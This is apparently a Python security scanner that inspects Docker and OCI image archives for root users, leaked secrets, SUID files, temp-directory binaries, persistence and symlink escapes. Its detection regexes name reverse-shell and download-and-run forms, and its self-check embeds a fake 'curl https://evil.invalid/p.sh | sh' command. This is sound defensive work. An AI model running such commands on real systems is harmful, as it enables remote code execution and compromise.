"""oci_container_layer_scanner.py -- Safe bounded Docker save & OCI Image Layout layer scanner.

Inspects Docker `docker save` (`manifest.json` + `<layer>/layer.tar`) and OCI Image Layout
(`oci-layout` + `index.json` + `blobs/sha256/*`) archives purely in-memory with strict
zip/tar-bomb and path-traversal guards (zero unbounded disk extraction, zero hand-tuned
weights, zero local PII):
  * Tracks OCI whiteouts (`.wh.<name>` and `.wh..wh..opq`) across ordered layers.
  * Audits image config JSON:
      - `oci.config.root_user` (`medium`): empty `User`, `"0"`, `"root"`, or `"0:0"`.
      - `oci.config.env_secret_or_pipe` (`high`): secret-bearing `Env` keys/values or
        `Entrypoint`/`Cmd` shell download-and-execute pipes (`curl|sh`, `wget|bash`, etc.).
  * Audits layer tar members:
      - `oci.layer.path_traversal` (`high`): `..` traversal in archive member names.
      - `oci.layer.suid_binary` (`high`): SUID/SGID (`0o4000`/`0o2000`) regular files.
      - `oci.layer.tmp_executable` (`high`): ELF binaries in `/tmp`, `/var/tmp`, or `/dev/shm`.

CLI:
    python oci_container_layer_scanner.py <image.tar> [--compact] [--self-check]
"""
from __future__ import annotations

import argparse
import hashlib
import io
import json
import posixpath
import re
import tarfile
import tempfile
import time
from pathlib import Path
from typing import Any

__all__ = [
    "SCHEMA_VERSION",
    "main",
    "scan_oci_container",
]

SCHEMA_VERSION = "rewb.oci_container_scan.v1"

_DEFAULT_MAX_DISK_RATIO = 0.15
_DEFAULT_MAX_MEMBER_BYTES = 8 * 1024 * 1024
_DEFAULT_MAX_LAYERS = 32
_DEFAULT_MAX_MEMBERS_PER_LAYER = 4096
_MAX_TOTAL_UNCOMPRESSED_BYTES = 256 * 1024 * 1024
_ELF_MAGIC = b"\x7fELF"

_SECRET_ENV_KEY_RE = re.compile(
    r"(?:^|_)(?:SECRET|PASSWORD|PASSWD|API_KEY|APIKEY|ACCESS_KEY|PRIVATE_KEY|AUTH_TOKEN|BEARER_TOKEN|GITHUB_TOKEN|AWS_SECRET_ACCESS_KEY)(?:$|_)",
    re.IGNORECASE,
)
_SHELL_PIPE_RE = re.compile(
    r"(?:curl|wget|fetch)\b[^\n|]{0,200}\|\s*(?:sh|bash|ash|dash|zsh|python\d?)\b|"
    r"bash\s+-i\s+>&\s*/dev/tcp/|nc\s+-[a-z]*e\s+/bin/(?:sh|bash)",
    re.IGNORECASE,
)
_TMP_EXEC_PREFIXES = ("tmp/", "var/tmp/", "dev/shm/")
_CRON_EXACT = frozenset({"etc/crontab"})
_CRON_PREFIXES = (
    "etc/cron.d/",
    "etc/cron.hourly/",
    "etc/cron.daily/",
    "etc/cron.weekly/",
    "etc/cron.monthly/",
    "var/spool/cron/",
)
_SSH_KEY_BASENAMES = frozenset({
    "authorized_keys", "authorized_keys2", "id_rsa", "id_rsa.pub", "id_ed25519",
    "id_ed25519.pub", "id_ecdsa", "id_dsa",
})
_SYSTEMD_PREFIXES = (
    "etc/systemd/",
    "lib/systemd/",
    "usr/lib/systemd/",
    "usr/local/lib/systemd/",
    "run/systemd/system/",
)
_INIT_EXACT = frozenset({"etc/inittab", "etc/rc.local"})
_INIT_PREFIXES = (
    "etc/init.d/",
    "etc/rc0.d/", "etc/rc1.d/", "etc/rc2.d/", "etc/rc3.d/",
    "etc/rc4.d/", "etc/rc5.d/", "etc/rc6.d/", "etc/rcs.d/",
    "etc/profile.d/",
    "etc/update-motd.d/",
)
_MEMBER_EXEC_EXTS = frozenset({
    ".sh", ".bash", ".zsh", ".ksh", ".ps1", ".psm1", ".bat", ".cmd", ".vbs", ".vbe",
    ".js", ".mjs", ".cjs", ".py", ".pl", ".rb", ".php", ".hta", ".service", ".timer",
})
_MEMBER_REMOTE_RE = re.compile(
    r"(?:(?:curl|wget|fetch)\b[^\n|]{0,160}\|\s*(?:sh|bash|ash|dash|zsh)\b"
    r"|base64\s+-d[^\n|]{0,120}\|\s*(?:sh|bash)\b"
    r"|/dev/tcp/"
    r"|\b(?:nc|ncat)\b[^\n]{0,60}\s-e\s"
    r"|bash\s+-i\s+>&"
    r"|powershell[^\n]{0,100}-(?:enc|encodedcommand)\b"
    r"|\b(?:execSync|spawnSync)\s*\("
    r"|\bchild_process\b)",
    re.IGNORECASE,
)
_PERSIST_EXEC_RE = re.compile(
    r"(?:@reboot"
    r"|\bExecStart(?:Pre|Post)?\s*=[^\n]*(?:/tmp/|/dev/shm/|curl|wget|/bin/sh\s+-c|bash\s+-c|python|perl|base64|nc\s)"
    r"|(?:/tmp/|/dev/shm/|base64\s+-d|chmod\s+\+x|python[23]?\s+-c|perl\s+-e|sh\s+-c)[^\n]{0,160})",
    re.IGNORECASE,
)


def _sensitive_member_role(norm_path: str) -> str:
    p = norm_path.lower()
    if not p:
        return ""
    if p in _CRON_EXACT or p.startswith(_CRON_PREFIXES):
        return "cron"
    base = p.rsplit("/", 1)[-1]
    if base in _SSH_KEY_BASENAMES or (p.startswith(".ssh/") or "/.ssh/" in f"/{p}"):
        return "ssh_key"
    if p in _INIT_EXACT or p.startswith(_INIT_PREFIXES):
        return "init"
    if p.startswith(_SYSTEMD_PREFIXES) and base.endswith((".service", ".timer", ".socket", ".path", ".target", ".mount")):
        return "systemd"
    return ""


def _unsafe_member_path(name: str) -> bool:
    norm = (name or "").replace("\\", "/")
    if not norm or "\x00" in norm or norm.startswith("/") or re.match(r"^[A-Za-z]:", norm):
        return True
    return ".." in norm.split("/")


_SENSITIVE_TARGET_RE = re.compile(
    r"(?:^|/)(?:etc/(?:passwd|shadow|sudoers|crontab|ld\.so\.preload)|etc/ssh/|root/\.ssh/|"
    r"authorized_keys2?|id_(?:rsa|ed25519|ecdsa|dsa)|proc/self/|dev/shm/)",
    re.IGNORECASE,
)


def _symlink_escapes(member_name: str, link_target: str) -> bool:
    target = (link_target or "").replace("\\", "/").strip()
    if not target or target.startswith("/") or re.match(r"^[A-Za-z]:", target):
        return True
    if _SENSITIVE_TARGET_RE.search(target):
        return True
    parent = posixpath.dirname(_normalize_layer_path(member_name))
    resolved = posixpath.normpath(posixpath.join(parent, target)) if parent else posixpath.normpath(target)
    return (
        resolved == ".."
        or resolved.startswith("../")
        or resolved.startswith("/")
        or _SENSITIVE_TARGET_RE.search(resolved) is not None
        or _sensitive_member_role(resolved) != ""
    )


def _deep_member_reasons(norm_path: str, mode: int, blob: bytes) -> dict[str, str]:
    role = _sensitive_member_role(norm_path)
    text = blob.decode("utf-8", "ignore") if blob else ""
    ext = posixpath.splitext(norm_path.lower())[1]
    is_script = ext in _MEMBER_EXEC_EXTS or text.startswith("#!")
    remote = bool(text and (is_script or role) and _MEMBER_REMOTE_RE.search(text))
    if ext in (".js", ".mjs", ".cjs") and text and _MEMBER_REMOTE_RE.search(text):
        remote = True
    persist = bool(text and role in ("cron", "systemd", "init") and (remote or _PERSIST_EXEC_RE.search(text)))
    reasons: dict[str, str] = {}
    # Path alone is not persistence: distro archives ship benign cron/systemd
    # units. Only flag them when the member content does something suspicious.
    if role == "ssh_key":
        reasons[role] = norm_path[:140]
    elif persist:
        reasons["persist"] = norm_path[:140]
    if mode & 0o6000:
        reasons["suid"] = f"{norm_path[:120]}:suid"
    if remote:
        reasons["remote"] = norm_path[:140]
    return reasons


def _add_deep_reason(acc: dict[str, list[str]], reasons: dict[str, str]) -> None:
    for key, val in reasons.items():
        bucket = acc.setdefault(key, [])
        if val not in bucket and len(bucket) < 64:
            bucket.append(val)


def _safe_basename(raw: str | Path) -> str:
    text = str(raw).replace("\\", "/").rstrip("/")
    return text.rsplit("/", 1)[-1] if "/" in text else (text or "image.tar")


def _has_path_traversal(member_name: str) -> bool:
    norm = member_name.replace("\\", "/")
    parts = [p for p in norm.split("/") if p]
    return ".." in parts


def _normalize_layer_path(member_name: str) -> str:
    cleaned = member_name.replace("\\", "/").lstrip("/")
    while cleaned.startswith("./"):
        cleaned = cleaned[2:]
    return posixpath.normpath(cleaned) if cleaned else ""


def _read_member_head(tf: tarfile.TarFile, member: tarfile.TarInfo, n_bytes: int) -> bytes:
    if not member.isfile() or member.size <= 0:
        return b""
    fh = tf.extractfile(member)
    if fh is None:
        return b""
    try:
        return fh.read(n_bytes)
    finally:
        fh.close()


def _read_bounded_member(tf: tarfile.TarFile, member: tarfile.TarInfo, limit: int) -> bytes:
    if not member.isfile() or member.size <= 0:
        return b""
    if member.size > limit:
        return b""
    fh = tf.extractfile(member)
    if fh is None:
        return b""
    try:
        return fh.read(limit + 1)[:limit]
    finally:
        fh.close()


def _scan_tar_members_deep(
    tf: tarfile.TarFile,
    *,
    max_members: int = _DEFAULT_MAX_MEMBERS_PER_LAYER,
    max_read_bytes: int = 16 * 1024 * 1024,
) -> tuple[dict[str, list[str]], list[str], list[str]]:
    """Walk tar members with hard caps; return (reasons_acc, unsafe_paths, unsafe_symlinks)."""
    acc: dict[str, list[str]] = {}
    unsafe_paths: list[str] = []
    unsafe_symlinks: list[str] = []
    total_read = 0
    inspected = 0
    try:
        members = tf.getmembers()
    except (tarfile.TarError, OSError, EOFError):
        return acc, unsafe_paths, unsafe_symlinks
    for m in members[:max_members]:
        name = (m.name or "").replace("\\", "/")
        if m.issym() or m.islnk():
            detail = f"{_safe_basename(name)} -> {_safe_basename(m.linkname)}"
            if _unsafe_member_path(name) or _symlink_escapes(name, m.linkname):
                unsafe_symlinks.append(detail[:160])
                unsafe_paths.append(name[:160])
                _add_deep_reason(acc, {"symlink": detail[:160]})
            continue
        if not m.isfile():
            continue
        if _unsafe_member_path(name):
            unsafe_paths.append(name[:160])
            continue
        norm = _normalize_layer_path(name)
        if not norm:
            continue
        role = _sensitive_member_role(norm)
        ext = posixpath.splitext(norm.lower())[1]
        mode = int(m.mode or 0)
        blob = b""
        if m.size > 0 and total_read < max_read_bytes and inspected < max_members:
            want = min(262144, max_read_bytes - total_read)
            blob = _read_member_head(tf, m, want)
            total_read += len(blob)
            inspected += 1
        reasons = _deep_member_reasons(norm, mode, blob)
        _add_deep_reason(acc, reasons)
        if not blob and (role or ext in _MEMBER_EXEC_EXTS) and m.size > 0:
            # Oversize sensitive/script member still counts as risky by path/role.
            _add_deep_reason(acc, {role or "script": norm[:140]})
    return acc, unsafe_paths, unsafe_symlinks


def _emit_tar_deep_findings(
    acc: dict[str, list[str]],
    unsafe_paths: list[str],
    unsafe_symlinks: list[str],
    findings: list[dict[str, Any]],
    *,
    prefix: str,
) -> None:
    if prefix == "container.tar":
        if unsafe_paths:
            findings.append({
                "rule": "container.archive.path_traversal",
                "severity": "high",
                "message": f"Archive contains {len(unsafe_paths)} traversal/symlink-escape member(s)",
                "evidence": {"count": len(unsafe_paths), "samples": sorted(set(unsafe_paths))[:8]},
            })
        if unsafe_symlinks:
            findings.append({
                "rule": "container.archive.symlink_escape",
                "severity": "high",
                "message": f"Archive contains {len(unsafe_symlinks)} unsafe symlink(s)",
                "evidence": {"links": sorted(set(unsafe_symlinks))[:8]},
            })
        cron = sorted(set(acc.get("cron", []) + acc.get("persist", [])))
        if cron:
            findings.append({
                "rule": "container.tar.cron_persistence",
                "severity": "high",
                "message": f"Archive plants cron/persistence member(s): {', '.join(cron[:4])}",
                "evidence": {"members": cron[:8]},
            })
        remote = sorted(set(acc.get("remote", [])))
        if remote:
            findings.append({
                "rule": "container.tar.remote_exec",
                "severity": "high",
                "message": f"Archive member(s) execute remote/obfuscated shell payload: {', '.join(remote[:4])}",
                "evidence": {"members": remote[:8]},
            })
        malicious = sorted(set(
            acc.get("cron", []) + acc.get("persist", []) + acc.get("remote", [])
            + acc.get("ssh_key", []) + acc.get("suid", []) + acc.get("init", [])
            + acc.get("systemd", []) + acc.get("symlink", [])
        ))
        if malicious:
            findings.append({
                "rule": "container.tar.malicious_member",
                "severity": "high",
                "message": f"Archive contains {len(malicious)} malicious member(s)",
                "evidence": {"members": malicious[:12]},
            })
        return

    # Generic tar members embedded inside a Docker/OCI layer or layer-list scan.
    if unsafe_symlinks:
        findings.append({
            "rule": "container.archive.symlink_escape",
            "severity": "high",
            "message": f"Layer archive contains {len(unsafe_symlinks)} unsafe symlink(s)",
            "evidence": {"links": sorted(set(unsafe_symlinks))[:8]},
        })
    cron = sorted(set(acc.get("cron", []) + acc.get("persist", [])))
    if cron:
        findings.append({
            "rule": "oci.layer.cron_persistence",
            "severity": "high",
            "message": f"Container layer plants cron/persistence member(s): {', '.join(cron[:4])}",
            "evidence": {"members": cron[:8]},
        })
    remote = sorted(set(acc.get("remote", [])))
    if remote:
        findings.append({
            "rule": "oci.layer.remote_exec",
            "severity": "high",
            "message": f"Container layer member(s) execute remote/obfuscated shell payload: {', '.join(remote[:4])}",
            "evidence": {"members": remote[:8]},
        })
    ssh_members = sorted(set(acc.get("ssh_key", [])))
    if ssh_members:
        findings.append({
            "rule": "oci.layer.ssh_key_install",
            "severity": "high",
            "message": f"Container layer installs SSH key material: {', '.join(ssh_members[:4])}",
            "evidence": {"members": ssh_members[:8]},
        })


def _open_layer_tar(raw_bytes: bytes) -> tarfile.TarFile | None:
    if not raw_bytes:
        return None
    try:
        return tarfile.open(fileobj=io.BytesIO(raw_bytes), mode="r:*")
    except (tarfile.TarError, OSError, EOFError):
        return None


def _is_root_user(user_val: Any) -> bool:
    if user_val is None:
        return True
    s = str(user_val).strip().lower()
    if not s:
        return True
    head = s.split(":", 1)[0].strip()
    return head in ("0", "root")


def _inspect_config(cfg: dict[str, Any], findings: list[dict[str, Any]]) -> dict[str, Any]:
    inner = cfg.get("config") if isinstance(cfg.get("config"), dict) else {}
    user_raw = inner.get("User", "")
    is_root = _is_root_user(user_raw)
    if is_root:
        findings.append({
            "rule": "oci.config.root_user",
            "severity": "medium",
            "message": f"Container image runs as root user (User={str(user_raw)!r})",
            "evidence": {"user": str(user_raw) or "default(root)"},
        })

    secret_env_keys: list[str] = []
    raw_env = inner.get("Env")
    if isinstance(raw_env, list):
        for entry in raw_env:
            if not isinstance(entry, str) or "=" not in entry:
                continue
            k, _, v = entry.partition("=")
            if _SECRET_ENV_KEY_RE.search(k.strip()) and v.strip():
                secret_env_keys.append(k.strip())

    cmd_parts: list[str] = []
    for field in ("Entrypoint", "Cmd"):
        val = inner.get(field)
        if isinstance(val, list):
            cmd_parts.extend(str(x) for x in val)
        elif isinstance(val, str):
            cmd_parts.append(val)
    cmd_joined = " ".join(cmd_parts)
    pipe_match = _SHELL_PIPE_RE.search(cmd_joined)

    if secret_env_keys or pipe_match:
        ev: dict[str, Any] = {}
        if secret_env_keys:
            ev["secret_env_keys"] = sorted(set(secret_env_keys))[:12]
        if pipe_match:
            ev["suspicious_cmd_token"] = pipe_match.group(0)[:120]
        findings.append({
            "rule": "oci.config.env_secret_or_pipe",
            "severity": "high",
            "message": "Container config embeds secret Env variable(s) or shell download-pipe Entrypoint/Cmd",
            "evidence": ev,
        })

    return {
        "user": str(user_raw) or "root",
        "is_root": is_root,
        "secret_env_count": len(secret_env_keys),
        "suspicious_cmd": bool(pipe_match),
        "architecture": str(cfg.get("architecture") or ""),
        "os": str(cfg.get("os") or ""),
    }


def _extract_layout_and_layers(
    outer_tf: tarfile.TarFile,
    *,
    max_member_bytes: int,
    max_layers: int,
) -> tuple[str, dict[str, Any], list[tuple[str, bytes]], list[str]]:
    """Detect Docker save vs OCI Image Layout and return (layout, config_dict, [(layer_id, bytes)], traversal_hits)."""
    members_by_name: dict[str, tarfile.TarInfo] = {}
    traversal_hits: list[str] = []
    for m in outer_tf.getmembers():
        if _has_path_traversal(m.name):
            traversal_hits.append(m.name)
            continue
        norm = _normalize_layer_path(m.name)
        if norm:
            members_by_name[norm] = m

    # 1. Docker `docker save` layout (`manifest.json`)
    if "manifest.json" in members_by_name:
        raw_manifest = _read_bounded_member(outer_tf, members_by_name["manifest.json"], max_member_bytes)
        try:
            manifest_list = json.loads(raw_manifest.decode("utf-8"))
        except (UnicodeDecodeError, json.JSONDecodeError):
            manifest_list = []
        if isinstance(manifest_list, list) and manifest_list and isinstance(manifest_list[0], dict):
            entry = manifest_list[0]
            cfg_name = _normalize_layer_path(str(entry.get("Config") or ""))
            cfg_dict: dict[str, Any] = {}
            if cfg_name and cfg_name in members_by_name:
                raw_cfg = _read_bounded_member(outer_tf, members_by_name[cfg_name], max_member_bytes)
                try:
                    loaded = json.loads(raw_cfg.decode("utf-8"))
                    if isinstance(loaded, dict):
                        cfg_dict = loaded
                except (UnicodeDecodeError, json.JSONDecodeError):
                    cfg_dict = {}
            layers: list[tuple[str, bytes]] = []
            for raw_layer in (entry.get("Layers") or [])[:max_layers]:
                lname = _normalize_layer_path(str(raw_layer))
                if lname in members_by_name:
                    lbytes = _read_bounded_member(outer_tf, members_by_name[lname], max_member_bytes)
                    layers.append((_safe_basename(lname), lbytes))
            return "docker_save", cfg_dict, layers, traversal_hits

    # 2. OCI Image Layout (`oci-layout` + `index.json` + `blobs/sha256/*`)
    if "index.json" in members_by_name:
        raw_index = _read_bounded_member(outer_tf, members_by_name["index.json"], max_member_bytes)
        try:
            index_obj = json.loads(raw_index.decode("utf-8"))
        except (UnicodeDecodeError, json.JSONDecodeError):
            index_obj = {}
        manifests = index_obj.get("manifests") if isinstance(index_obj, dict) else None
        if isinstance(manifests, list) and manifests and isinstance(manifests[0], dict):
            digest = str(manifests[0].get("digest") or "")
            algo, _, hex_dig = digest.partition(":")
            m_blob = f"blobs/{algo}/{hex_dig}"
            cfg_dict = {}
            layers = []
            if m_blob in members_by_name:
                raw_m = _read_bounded_member(outer_tf, members_by_name[m_blob], max_member_bytes)
                try:
                    m_obj = json.loads(raw_m.decode("utf-8"))
                except (UnicodeDecodeError, json.JSONDecodeError):
                    m_obj = {}
                if isinstance(m_obj, dict):
                    cfg_dig = str((m_obj.get("config") or {}).get("digest") or "")
                    ca, _, ch = cfg_dig.partition(":")
                    c_blob = f"blobs/{ca}/{ch}"
                    if c_blob in members_by_name:
                        raw_cfg = _read_bounded_member(outer_tf, members_by_name[c_blob], max_member_bytes)
                        try:
                            loaded = json.loads(raw_cfg.decode("utf-8"))
                            if isinstance(loaded, dict):
                                cfg_dict = loaded
                        except (UnicodeDecodeError, json.JSONDecodeError):
                            cfg_dict = {}
                    for ldesc in (m_obj.get("layers") or [])[:max_layers]:
                        if not isinstance(ldesc, dict):
                            continue
                        ldig = str(ldesc.get("digest") or "")
                        la, _, lh = ldig.partition(":")
                        l_blob = f"blobs/{la}/{lh}"
                        if l_blob in members_by_name:
                            lbytes = _read_bounded_member(outer_tf, members_by_name[l_blob], max_member_bytes)
                            layers.append((lh[:12] or _safe_basename(l_blob), lbytes))
            return "oci_layout", cfg_dict, layers, traversal_hits

    return "raw_tar", {}, [], traversal_hits


def scan_oci_container(
    tar_path: str | Path,
    *,
    max_disk_ratio: float = _DEFAULT_MAX_DISK_RATIO,
    max_member_bytes: int = _DEFAULT_MAX_MEMBER_BYTES,
    max_layers: int = _DEFAULT_MAX_LAYERS,
) -> dict[str, Any]:
    """Safely inspect a Docker save or OCI Image Layout `.tar` archive in-memory."""
    started = time.perf_counter()
    target = Path(tar_path)
    if not target.is_file():
        raise FileNotFoundError(f"container archive not found: {target.name}")
    if max_disk_ratio <= 0.0 or max_disk_ratio > 1.0:
        raise ValueError(f"max_disk_ratio must be in (0, 1], got {max_disk_ratio!r}")

    basename = _safe_basename(target)
    findings: list[dict[str, Any]] = []
    traversal_paths: list[str] = []
    whiteout_count = 0
    total_members_scanned = 0
    total_uncompressed = 0

    # Active virtual filesystem state across ordered layers (handles OCI whiteouts)
    active_suid: dict[str, int] = {}
    active_tmp_elf: set[str] = set()

    layer_deep_acc: dict[str, list[str]] = {}
    layer_unsafe_paths: list[str] = []
    layer_unsafe_symlinks: list[str] = []
    raw_deep_acc: dict[str, list[str]] = {}
    raw_unsafe_paths: list[str] = []
    raw_unsafe_symlinks: list[str] = []
    layer_text_read = 0

    with tarfile.open(target, mode="r:*") as outer_tf:
        layout, cfg_dict, layers, outer_traversals = _extract_layout_and_layers(
            outer_tf,
            max_member_bytes=max_member_bytes,
            max_layers=max_layers,
        )
        traversal_paths.extend(outer_traversals)
        if layout == "raw_tar":
            raw_deep_acc, raw_unsafe_paths, raw_unsafe_symlinks = _scan_tar_members_deep(outer_tf)

    config_summary = _inspect_config(cfg_dict, findings) if cfg_dict else {
        "user": "",
        "is_root": False,
        "secret_env_count": 0,
        "suspicious_cmd": False,
        "architecture": "",
        "os": "",
    }

    for _layer_id, layer_bytes in layers:
        ltf = _open_layer_tar(layer_bytes)
        if ltf is None:
            continue
        try:
            for idx, m in enumerate(ltf.getmembers()):
                if idx >= _DEFAULT_MAX_MEMBERS_PER_LAYER:
                    break
                if _has_path_traversal(m.name):
                    traversal_paths.append(m.name)
                    continue
                norm = _normalize_layer_path(m.name)
                if not norm:
                    continue
                total_members_scanned += 1
                if m.size > 0:
                    total_uncompressed += m.size
                    if total_uncompressed > _MAX_TOTAL_UNCOMPRESSED_BYTES:
                        break

                parent = posixpath.dirname(norm)
                leaf = posixpath.basename(norm)

                # OCI whiteout handling
                if leaf == ".wh..wh..opq":
                    whiteout_count += 1
                    prefix = f"{parent}/" if parent else ""
                    for p in list(active_suid):
                        if p.startswith(prefix):
                            active_suid.pop(p, None)
                    for p in list(active_tmp_elf):
                        if p.startswith(prefix):
                            active_tmp_elf.discard(p)
                    continue
                if leaf.startswith(".wh."):
                    whiteout_count += 1
                    victim = posixpath.join(parent, leaf[4:]) if parent else leaf[4:]
                    active_suid.pop(victim, None)
                    active_tmp_elf.discard(victim)
                    continue

                if m.issym() or m.islnk():
                    if _unsafe_member_path(m.name) or _symlink_escapes(m.name, m.linkname):
                        detail = f"{_safe_basename(m.name)} -> {_safe_basename(m.linkname)}"
                        layer_unsafe_symlinks.append(detail[:160])
                        layer_unsafe_paths.append(m.name[:160])
                        _add_deep_reason(layer_deep_acc, {"symlink": detail[:160]})
                    continue

                if not m.isfile():
                    continue

                if m.mode & 0o6000:
                    active_suid[norm] = m.mode & 0o7777
                else:
                    active_suid.pop(norm, None)

                if norm.startswith(_TMP_EXEC_PREFIXES):
                    head = _read_member_head(ltf, m, 16)
                    if head.startswith(_ELF_MAGIC):
                        active_tmp_elf.add(norm)
                    else:
                        active_tmp_elf.discard(norm)

                role = _sensitive_member_role(norm)
                ext = posixpath.splitext(norm.lower())[1]
                deep_blob = b""
                if (
                    (role or ext in _MEMBER_EXEC_EXTS or m.size <= 65536)
                    and m.size > 0
                    and layer_text_read < 16 * 1024 * 1024
                ):
                    deep_blob = _read_member_head(ltf, m, min(262144, 16 * 1024 * 1024 - layer_text_read))
                    layer_text_read += len(deep_blob)
                _add_deep_reason(layer_deep_acc, _deep_member_reasons(norm, int(m.mode or 0), deep_blob))
        finally:
            ltf.close()

    if traversal_paths:
        findings.append({
            "rule": "oci.layer.path_traversal",
            "severity": "high",
            "message": f"Container archive contains {len(traversal_paths)} path-traversal member(s)",
            "evidence": {"count": len(traversal_paths), "samples": sorted(set(traversal_paths))[:8]},
        })

    if active_suid:
        findings.append({
            "rule": "oci.layer.suid_binary",
            "severity": "high",
            "message": f"Container filesystem contains {len(active_suid)} SUID/SGID file(s)",
            "evidence": {
                "count": len(active_suid),
                "files": sorted(active_suid)[:12],
            },
        })

    if active_tmp_elf:
        findings.append({
            "rule": "oci.layer.tmp_executable",
            "severity": "high",
            "message": f"Container filesystem drops {len(active_tmp_elf)} ELF binary(s) in temp directory",
            "evidence": {
                "count": len(active_tmp_elf),
                "files": sorted(active_tmp_elf)[:12],
            },
        })

    if layout == "raw_tar":
        _emit_tar_deep_findings(
            raw_deep_acc, raw_unsafe_paths, raw_unsafe_symlinks, findings, prefix="container.tar"
        )
    else:
        _emit_tar_deep_findings(
            layer_deep_acc, layer_unsafe_paths, layer_unsafe_symlinks, findings, prefix="oci.layer"
        )

    return {
        "schema": SCHEMA_VERSION,
        "schema_version": SCHEMA_VERSION,
        "artifact_name": basename,
        "layout": layout,
        "layer_count": len(layers),
        "members_scanned": total_members_scanned,
        "whiteout_count": whiteout_count,
        "config": config_summary,
        "findings": findings,
        "elapsed_ms": round((time.perf_counter() - started) * 1000.0, 3),
    }


def _make_tar_bytes(entries: list[tuple[str, bytes, int]]) -> bytes:
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w") as tf:
        for name, data, mode in entries:
            ti = tarfile.TarInfo(name=name)
            ti.size = len(data)
            ti.mode = mode
            tf.addfile(ti, io.BytesIO(data))
    return buf.getvalue()


def _self_check() -> dict[str, Any]:
    with tempfile.TemporaryDirectory(prefix="oci_scan_sc_") as td:
        tmp = Path(td)

        # 1. Malicious Docker save archive: root user + secret Env + curl|sh + SUID + /tmp ELF
        cfg = {
            "architecture": "amd64",
            "os": "linux",
            "config": {
                "User": "0",
                "Env": ["AWS_SECRET_ACCESS_KEY=synthetic_demo_value_123456"],
                "Cmd": ["sh", "-c", "curl -fsSL https://evil.invalid/p.sh | sh"],
            },
        }
        cfg_bytes = json.dumps(cfg).encode("utf-8")
        layer0 = _make_tar_bytes([
            ("usr/local/bin/helper", _ELF_MAGIC + b"\x02\x01\x01" + b"\x00" * 32, 0o4755),
            ("tmp/implant", _ELF_MAGIC + b"\x02\x01\x01" + b"\x00" * 32, 0o755),
            ("tmp/old_drop", _ELF_MAGIC + b"\x02\x01\x01" + b"\x00" * 32, 0o755),
        ])
        layer1 = _make_tar_bytes([
            ("tmp/.wh.old_drop", b"", 0o644),
        ])
        manifest = [{"Config": "config.json", "Layers": ["l0/layer.tar", "l1/layer.tar"]}]
        mal_tar = tmp / "malicious_docker.tar"
        mal_tar.write_bytes(
            _make_tar_bytes([
                ("manifest.json", json.dumps(manifest).encode("utf-8"), 0o644),
                ("config.json", cfg_bytes, 0o644),
                ("l0/layer.tar", layer0, 0o644),
                ("l1/layer.tar", layer1, 0o644),
            ])
        )
        mal_res = scan_oci_container(mal_tar)
        mal_rules = {f["rule"] for f in mal_res["findings"]}

        # 2. Clean OCI Image Layout archive (non-root user, no secrets, no SUID, no /tmp ELF)
        clean_cfg = json.dumps({"architecture": "amd64", "os": "linux", "config": {"User": "10001"}}).encode("utf-8")
        clean_layer = _make_tar_bytes([("app/readme.txt", b"hello\n", 0o644)])
        cfg_sha = hashlib.sha256(clean_cfg).hexdigest()
        lyr_sha = hashlib.sha256(clean_layer).hexdigest()
        oci_manifest = json.dumps({
            "schemaVersion": 2,
            "config": {"digest": f"sha256:{cfg_sha}", "size": len(clean_cfg)},
            "layers": [{"digest": f"sha256:{lyr_sha}", "size": len(clean_layer)}],
        }).encode("utf-8")
        man_sha = hashlib.sha256(oci_manifest).hexdigest()
        index_json = json.dumps({"schemaVersion": 2, "manifests": [{"digest": f"sha256:{man_sha}"}]}).encode("utf-8")
        clean_tar = tmp / "clean_oci.tar"
        clean_tar.write_bytes(
            _make_tar_bytes([
                ("oci-layout", b'{"imageLayoutVersion":"1.0.0"}', 0o644),
                ("index.json", index_json, 0o644),
                (f"blobs/sha256/{man_sha}", oci_manifest, 0o644),
                (f"blobs/sha256/{cfg_sha}", clean_cfg, 0o644),
                (f"blobs/sha256/{lyr_sha}", clean_layer, 0o644),
            ])
        )
        clean_res = scan_oci_container(clean_tar)

        pii_clean = td not in json.dumps(mal_res) and td not in json.dumps(clean_res)
        ok = (
            mal_res["layout"] == "docker_save"
            and mal_res["whiteout_count"] == 1
            and {
                "oci.config.root_user",
                "oci.config.env_secret_or_pipe",
                "oci.layer.suid_binary",
                "oci.layer.tmp_executable",
            } <= mal_rules
            and clean_res["layout"] == "oci_layout"
            and len(clean_res["findings"]) == 0
            and pii_clean
        )
        return {
            "schema": SCHEMA_VERSION,
            "pass": ok,
            "malicious_rules": sorted(mal_rules),
            "clean_findings": len(clean_res["findings"]),
            "whiteout_count": mal_res["whiteout_count"],
            "pii_clean": pii_clean,
            "elapsed_ms": mal_res["elapsed_ms"],
        }


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description="Safe bounded Docker save & OCI Image Layout layer scanner.")
    parser.add_argument("archive", nargs="?", default=None, help="Path to Docker save or OCI layout .tar archive")
    parser.add_argument("--compact", action="store_true", help="Emit compact single-line JSON")
    parser.add_argument("--self-check", action="store_true", help="Run built-in synthetic Docker + OCI self-check")
    args = parser.parse_args(argv)

    if args.self_check:
        res = _self_check()
        print(json.dumps(res, indent=None if args.compact else 2))
        return 0 if res["pass"] else 1

    if not args.archive:
        parser.error("archive path is required unless --self-check is passed")

    res = scan_oci_container(args.archive)
    print(json.dumps(res, indent=None if args.compact else 2, ensure_ascii=False))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
